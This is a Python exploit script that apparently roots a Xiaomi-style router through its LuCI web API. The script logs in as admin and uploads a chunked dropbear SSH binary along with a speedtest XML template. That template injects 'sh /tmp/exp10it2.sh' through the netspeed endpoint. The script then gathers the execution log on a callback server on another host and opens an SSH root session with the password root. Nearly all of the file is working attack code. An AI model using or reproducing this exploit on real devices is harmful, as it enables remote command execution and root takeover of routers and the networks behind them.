#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Instrumented R3 exploit:
  * starts a local callback server (http 8000, raw tcp 8001)
  * uploads chunked payload + instrumented exp10it2.sh
  * triggers netspeed injection
  * proves RCE by the callback, and prints the remote execution log
"""
import hashlib
import io
import json
import os
import random
import re
import socket
import sys
import tarfile
import threading
import time
import gzip
import urllib.parse
import urllib.request
import getpass
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

R = "192.168.31.1"
HERE = os.path.dirname(os.path.abspath(__file__))
STOK_FILE = os.path.join(HERE, ".stok")
PAYLOAD_DIR = os.path.join(HERE, "payload_r3")
HOT_IP = "192.168.31.213"
HTTP_PORT = 8000
RAW_PORT = 8001
SSH_PORT = 122

OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))
events = []
raw_log = bytearray()


def http(url, data=None, headers=None, timeout=30):
    req = urllib.request.Request(url, data=data, headers=headers or {})
    with OPENER.open(req, timeout=timeout) as r:
        return r.read().decode("utf-8", "replace")


# ---------------- callbacks ----------------
class H(BaseHTTPRequestHandler):
    def do_GET(self):
        events.append(("http", self.path))
        print("      [callback] http %s" % self.path, flush=True)
        body = b""
        if self.path.startswith("/log/"):
            body = bytes(raw_log)
        self.send_response(200)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *a):
        pass


def raw_server():
    srv = socket.socket()
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(("0.0.0.0", RAW_PORT))
    srv.listen(5)
    while True:
        c, _ = srv.accept()
        c.settimeout(10)
        buf = bytearray()
        while True:
            try:
                d = c.recv(65536)
            except socket.timeout:
                break
            if not d:
                break
            buf += d
        c.close()
        raw_log.extend(buf)
        events.append(("raw", "%d bytes" % len(buf)))
        print("      [callback] raw tcp %d bytes" % len(buf), flush=True)


def start_servers():
    threading.Thread(target=lambda: ThreadingHTTPServer(("0.0.0.0", HTTP_PORT), H).serve_forever(),
                     daemon=True).start()
    threading.Thread(target=raw_server, daemon=True).start()
    print("[*] callback servers on %s:%d (http) and :%d (raw)" % (HOT_IP, HTTP_PORT, RAW_PORT))


# ---------------- router api ----------------
def login():
    html = http("http://%s/cgi-bin/luci/web" % R, timeout=10)
    mac = re.findall(r"deviceId = '([^']+)'", html)
    key = re.findall(r"key: '([^']+)'", html)
    if not mac or not key:
        sys.exit("cannot parse deviceId/key")
    mac, key = mac[0], key[0]
    pw = getpass.getpass("    router admin password (hidden): ")
    nonce = "0_%s_%d_%d" % (mac, int(time.time()), random.randint(1000, 9999))
    account = hashlib.sha1((pw + key).encode()).hexdigest()
    hashed = hashlib.sha1((nonce + account).encode()).hexdigest()
    body = urllib.parse.urlencode({"username": "admin", "password": hashed,
                                   "logtype": "2", "nonce": nonce}).encode()
    resp = http("http://%s/cgi-bin/luci/api/xqsystem/login" % R, body,
                {"Content-Type": "application/x-www-form-urlencoded"})
    tok = re.findall(r'"token":"(.*?)"', resp)
    if not tok:
        sys.exit("login failed: %s" % resp[:200])
    open(STOK_FILE, "w").write(tok[0])
    return tok[0]


def get_stok():
    if os.path.exists(STOK_FILE):
        s = open(STOK_FILE).read().strip()
        try:
            r = http("http://%s/cgi-bin/luci/;stok=%s/api/misystem/sys_info" % (R, s), timeout=6)
            if '"code":401' not in r and "Invalid token" not in r:
                print("[*] reuse stok %s..." % s[:10])
                return s
        except Exception:
            pass
        print("[!] cached stok expired")
    print("[*] login to router")
    return login()


def build_chunks():
    raw = open(os.path.join(PAYLOAD_DIR, "dropbearmulti_mips"), "rb").read()
    comp = gzip.compress(raw, compresslevel=9)
    tpl = open(os.path.join(PAYLOAD_DIR, "speedtest_urls.xml"), encoding="utf-8-sig").read()
    xml = tpl.format(router_ip_address=HOT_IP, command="sh /tmp/exp10it2.sh")
    pieces = [comp[i:i + 90 * 1024] for i in range(0, len(comp), 90 * 1024)]

    out = []
    for n, piece in enumerate(pieces):
        buf = io.BytesIO()
        with tarfile.open(fileobj=buf, mode="w:gz", compresslevel=9) as tar:
            def add(name, data, mode=0o644):
                ti = tarfile.TarInfo(name)
                ti.size = len(data)
                ti.mode = mode
                ti.mtime = int(time.time())
                tar.addfile(ti, io.BytesIO(data))
            add("dropbearmulti_%d" % n, piece)
            if n == len(pieces) - 1:
                add("speedtest_urls.xml", xml.encode("utf-8"))
                add("exp10it2.sh", open(os.path.join(PAYLOAD_DIR, "exp10it2.sh"), "rb").read(), 0o755)
        out.append(("payload_%d.tar.gz" % n, buf.getvalue()))
    for name, data in out:
        print("      %-18s %6d B" % (name, len(data)))
    return out


def upload(stok, chunks):
    base = "http://%s/cgi-bin/luci/;stok=%s/api/misystem/c_upload" % (R, stok)
    for name, data in chunks:
        b = "----WebKitFormBoundary" + hashlib.md5(os.urandom(8)).hexdigest()
        pre = ('--%s\r\nContent-Disposition: form-data; name="image"; filename="%s"\r\n'
               'Content-Type: application/x-gzip\r\n\r\n' % (b, name)).encode()
        post = ("\r\n--%s--\r\n" % b).encode()
        try:
            r = http(base, pre + data + post,
                     {"Content-Type": "multipart/form-data; boundary=%s" % b}, timeout=60)
            brief = r[:80].replace("\n", " ")
        except Exception as e:
            brief = "ERR %s" % e
        print("      %-18s -> %s" % (name, brief))


def trigger(stok):
    url = "http://%s/cgi-bin/luci/;stok=%s/api/xqnetdetect/netspeed" % (R, stok)
    for i in (1, 2):
        try:
            r = http(url, timeout=30)
            print("[*] netspeed #%d -> %s" % (i, r[:100].replace("\n", " ")))
        except Exception as e:
            print("[!] netspeed #%d ERR %s" % (i, e))
        time.sleep(2)


def port_open(port, timeout=2):
    try:
        s = socket.create_connection((R, port), timeout=timeout)
        s.close()
        return True
    except OSError:
        return False


def main():
    start_servers()
    stok = get_stok()
    chunks = build_chunks()
    print("\n[1] upload")
    upload(stok, chunks)
    time.sleep(1)
    print("\n[2] trigger")
    trigger(stok)
    print("\n[3] waiting for callback / port %d (60s)" % SSH_PORT)
    t0 = time.time()
    while time.time() - t0 < 60:
        if events:
            break
        if port_open(SSH_PORT):
            print("      port %d OPEN" % SSH_PORT)
            break
        sys.stdout.write(".")
        sys.stdout.flush()
        time.sleep(3)
    print()

    if raw_log:
        print("\n===== remote execution log =====")
        print(raw_log.decode("utf-8", "replace"))
        print("=================================")
    elif events:
        print("[+] callback received -> command execution CONFIRMED")
        # pull the log via http once raw may have failed
        try:
            time.sleep(2)
            txt = http("http://127.0.0.1:%d/log/x" % HTTP_PORT, timeout=8)
            if txt.strip():
                print(txt)
        except Exception:
            pass
    else:
        print("[!] no callback: injection did not run (files likely not extracted)")

    print("\nport22=%s port122=%s" % (port_open(22), port_open(SSH_PORT)))
    if port_open(SSH_PORT) or port_open(22):
        try:
            import paramiko
            port = SSH_PORT if port_open(SSH_PORT) else 22
            cli = paramiko.SSHClient()
            cli.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            cli.connect(R, port=port, username="root", password="root",
                        timeout=10, allow_agent=False, look_for_keys=False)
            print("[+] SSH OK on %d" % port)
            for cmd in ["cat /proc/mtd", "nvram get ssh_en; nvram get uart_en",
                        "ls -l /tmp/dropbearmulti 2>&1", "df -h | head -6"]:
                _, so, se = cli.exec_command(cmd, timeout=20)
                print("\n$ %s\n%s%s" % (cmd, so.read().decode("utf-8", "replace").strip(),
                                        se.read().decode("utf-8", "replace").strip()))
            cli.close()
        except Exception as e:
            print("[!] ssh failed: %r" % (e,))


if __name__ == "__main__":
    main()
